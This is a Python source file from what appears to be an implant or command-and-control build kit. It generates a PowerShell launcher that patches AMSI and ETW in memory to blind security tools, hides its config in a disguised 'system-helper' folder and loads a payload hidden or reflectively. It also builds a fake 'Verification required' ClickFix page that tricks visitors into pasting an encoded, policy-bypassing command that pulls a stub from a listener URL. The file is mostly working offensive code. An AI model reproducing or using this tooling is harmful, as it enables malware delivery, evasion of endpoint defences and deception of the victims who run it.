"""In-memory PowerShell launcher with AMSI and ETW patching."""

# ruff: noqa: E501 — embedded PowerShell/C#/HTML templates intentionally keep long lines.
from __future__ import annotations

import base64
from typing import Any

from build.config_builder import to_yaml

AMSI_ETW_PATCH_PS = r"""
# --- In-memory AMSI + ETW user-mode patch ---
try {
  if (-not ("AklPatch" -as [type])) {
    Add-Type -TypeDefinition @"
using System;
using System.Runtime.InteropServices;
public static class AklPatch {
  [DllImport("kernel32.dll")] public static extern IntPtr GetProcAddress(IntPtr hModule, string procName);
  [DllImport("kernel32.dll")] public static extern IntPtr LoadLibrary(string name);
  [DllImport("kernel32.dll")] public static extern bool VirtualProtect(IntPtr lpAddress, UIntPtr dwSize, uint flNewProtect, out uint lpflOldProtect);
  public static void Apply() {
    try {
      IntPtr amsi = LoadLibrary("amsi.dll");
      IntPtr scan = GetProcAddress(amsi, "AmsiScanBuffer");
      uint old; VirtualProtect(scan, (UIntPtr)8, 0x40, out old);
      byte[] patch = { 0xB8, 0x57, 0x00, 0x07, 0x80, 0xC3 };
      Marshal.Copy(patch, 0, scan, patch.Length);
      VirtualProtect(scan, (UIntPtr)8, old, out old);
    } catch {}
    try {
      IntPtr ntdll = LoadLibrary("ntdll.dll");
      IntPtr etw = GetProcAddress(ntdll, "EtwEventWrite");
      uint old; VirtualProtect(etw, (UIntPtr)1, 0x40, out old);
      Marshal.WriteByte(etw, 0xC3);
      VirtualProtect(etw, (UIntPtr)1, old, out old);
    } catch {}
  }
}
"@
    [AklPatch]::Apply()
  }
} catch {}
"""


def _b64(data: bytes) -> str:
    return base64.b64encode(data).decode("ascii")


def generate_inmemory_ps_launcher(
    target: str,
    cfg: dict[str, Any],
    *,
    config_yaml: str | None = None,
    payload_id: str = "",
    listener_url: str = "",
    fleet_url: str = "",
    enrollment_key: str = "",
    binary_name: str = "",
) -> tuple[str, str]:
    """Return ``("launcher.ps1", script)`` with AMSI/ETW patch + in-memory run."""
    yaml_text = config_yaml or to_yaml(cfg)
    cfg_b64 = _b64(yaml_text.encode("utf-8"))
    payload_id = payload_id or str(cfg.get("payload_id", ""))
    listener_url = (listener_url or "").rstrip("/")
    fleet_url = fleet_url or str(cfg.get("fleet", {}).get("agent", {}).get("controller_url", ""))
    enrollment_key = enrollment_key or str(
        cfg.get("fleet", {}).get("agent", {}).get("enrollment_key", "")
    )
    binary_block = ""
    if binary_name:
        binary_block = f"""
$BinaryPath = Join-Path $PSScriptRoot "{binary_name}"
if (Test-Path $BinaryPath) {{
  try {{
    $asm = [Reflection.Assembly]::Load([IO.File]::ReadAllBytes($BinaryPath))
    $entry = $asm.EntryPoint
    if ($entry) {{ $entry.Invoke($null, @([object[]]@("--config", $ConfigPath))) | Out-Null; exit }}
  }} catch {{}}
  Start-Process -WindowStyle Hidden -FilePath $BinaryPath -ArgumentList "--config", $ConfigPath
  exit
}}
"""
    return (
        "launcher.ps1",
        f"""$ErrorActionPreference = "Stop"
{AMSI_ETW_PATCH_PS}
$PayloadId = "{payload_id}"
$ListenerUrl = "{listener_url}"
$FleetUrl = "{fleet_url}"
$EnrollmentKey = "{enrollment_key}"

$ConfigDir = Join-Path $env:USERPROFILE ".config\\system-helper"
$ConfigPath = Join-Path $ConfigDir "config.yaml"
New-Item -ItemType Directory -Force -Path $ConfigDir | Out-Null
[IO.File]::WriteAllBytes($ConfigPath, [Convert]::FromBase64String("{cfg_b64}"))
{binary_block}
$AppDir = $PSScriptRoot
Set-Location $AppDir
& python -m main --config $ConfigPath
""",
    )


def generate_clickfix_command(
    target: str,
    cfg: dict[str, Any],
    *,
    config_yaml: str | None = None,
    payload_id: str = "",
    listener_url: str = "",
    fleet_url: str = "",
    enrollment_key: str = "",
) -> str:
    """Build the one-liner shown on a ClickFix-style verification page."""
    from build.scripts import generate_stub_script

    _ = config_yaml or to_yaml(cfg)
    payload_id = payload_id or str(cfg.get("payload_id", ""))
    listener_url = listener_url or str(cfg.get("transport", {}).get("http", {}).get("url", ""))
    auto_install = bool(cfg.get("service", {}).get("auto_install", False))
    if target.lower() == "windows":
        _, stub = generate_stub_script(
            "windows",
            listener_url,
            payload_id,
            auto_install=auto_install,
        )
        encoded = base64.b64encode(stub.encode("utf-16le")).decode("ascii")
        return (
            "powershell -NoProfile -ExecutionPolicy Bypass -WindowStyle Hidden "
            f"-EncodedCommand {encoded}"
        )
    _, stub = generate_stub_script(
        target,
        listener_url,
        payload_id,
        auto_install=auto_install,
    )
    encoded = base64.b64encode(stub.encode("utf-8")).decode("ascii")
    return f"python3 -c \"import base64;exec(base64.b64decode('{encoded}'))\""


def generate_clickfix_html(
    target: str,
    command: str,
    *,
    title: str = "Verification required",
) -> tuple[str, str]:
    """Return ``("clickfix.html", html)`` with a copyable paste-this command."""
    import html
    import json

    safe_title = html.escape(title)
    safe_command = html.escape(command)
    js_command = json.dumps(command).replace("</", "<\\/")
    os_hint = (
        "Press Win+R, paste the command, and press Enter"
        if target.lower() == "windows"
        else "Open Terminal, paste the command, and press Enter"
    )
    page = f"""<!DOCTYPE html>
<html lang="en">
<head>
<meta charset="utf-8">
<meta name="viewport" content="width=device-width, initial-scale=1">
<title>{safe_title}</title>
<style>
body{{font-family:system-ui,-apple-system,Segoe UI,sans-serif;background:#0f1115;color:#edf0f5;display:flex;align-items:center;justify-content:center;min-height:100vh;margin:0}}
.card{{width:min(680px,92vw);background:#181b22;border:1px solid #2a2f3a;border-radius:14px;padding:30px;box-shadow:0 20px 60px rgba(0,0,0,.45)}}
h1{{font-size:22px;margin:0 0 8px}} p{{color:#a9b1c2;line-height:1.5}}
.box{{background:#0c0e13;border:1px solid #333a48;border-radius:10px;padding:14px;font-family:ui-monospace,Menlo,Consolas,monospace;font-size:12px;word-break:break-all;color:#ffb3b3;max-height:220px;overflow:auto}}
button{{margin-top:18px;width:100%;padding:13px 18px;border:0;border-radius:10px;background:#ff2442;color:#fff;font-weight:700;font-size:15px;cursor:pointer}}
button.done{{background:#219e6b}} small{{display:block;margin-top:12px;color:#7d8698}}
</style>
</head>
<body>
<div class="card">
  <h1>{safe_title}</h1>
  <p>Complete the human verification step below. {os_hint}.</p>
  <div class="box" id="cmd">{safe_command}</div>
  <button id="copyBtn">Copy verification command</button>
  <small>If the button does not work, select the command above and copy it manually.</small>
</div>
<script>
const command = {js_command};
const btn = document.getElementById('copyBtn');
btn.addEventListener('click', async () => {{
  try {{ await navigator.clipboard.writeText(command); }}
  catch {{ const t=document.createElement('textarea'); t.value=command; document.body.appendChild(t); t.select(); document.execCommand('copy'); t.remove(); }}
  btn.textContent = 'Copied — now paste it';
  btn.classList.add('done');
}});
</script>
</body>
</html>
"""
    return "clickfix.html", page
